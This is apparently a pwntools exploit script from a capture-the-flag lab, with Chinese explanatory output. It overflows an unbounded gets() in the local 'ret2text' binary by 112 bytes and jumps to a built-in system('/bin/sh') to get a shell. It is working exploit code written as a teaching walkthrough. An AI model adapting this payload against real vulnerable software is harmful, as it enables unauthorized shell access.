#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text
=======================
目标: ./ret2text   (32 位 ELF, 仅开启 NX, 无 Canary, 无 PIE)

----
    python3 ret2text_exp.py                 # 交互式拿 shell
    python3 ret2text_exp.py --cmd "id"      # 自动执行命令并校验
"""
import argparse
import sys

from pwn import ELF, context, p32, process

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2text"
EXPECT_OFFSET = 112               # buf -> 返回地址
SYSTEM_BINSH = 0x0804863A         # secure() 内 system("/bin/sh") 的代码地址
BINSH = 0x08048763                # .rodata 中 "/bin/sh" 的地址


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2text exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> NX 开启: 栈上代码不可执行, 只能跳回程序已有的代码")
    print("-> 无 PIE : 代码段地址固定, 可以直接写死 0x0804xxxx")
    print("-> 无 canary: 可以一路覆盖到返回地址")

    step(2, "定位漏洞并实测偏移")
    print("main 里 gets(&buf) 没有长度限制:")
    print("  0x080486a7  lea  eax, [esp+0x1c]   ; buf 的地址")
    print("  0x080486ae  call gets@plt           ; 漏洞点")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2
    print(f"-> 填充 {off} 字节后就是 main 的返回地址")

    step(3, "收集利用要素: 程序自带的 system(\"/bin/sh\")")
    code = elf.read(SYSTEM_BINSH, 7)
    if code != b"\xc7\x04\x24" + p32(BINSH):
        print(f"! {SYSTEM_BINSH:#x} 处不是预期的 mov [esp], \"/bin/sh\"")
        return 2
    print(f"  {SYSTEM_BINSH:#x}: mov dword ptr [esp], {BINSH:#x}   ; \"/bin/sh\"")
    print(f"  {SYSTEM_BINSH + 7:#x}: call system@plt")
    print(f"-> 返回地址填 {SYSTEM_BINSH:#x}, main 返回后由程序自己完成 system(\"/bin/sh\")")

    step(4, "构造 payload")
    payload = b"A" * off + p32(SYSTEM_BINSH)
    layout(payload, off, [
        (0, off, "填充: buf(100) + 8 字节对齐 + saved ebp(4)"),
        (off, 4, f"返回地址 = {SYSTEM_BINSH:#x}  (secure 内 system(\"/bin/sh\"))"),
    ])

    step(5, "发送并验证")
    p = process(BIN)
    p.sendline(payload)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
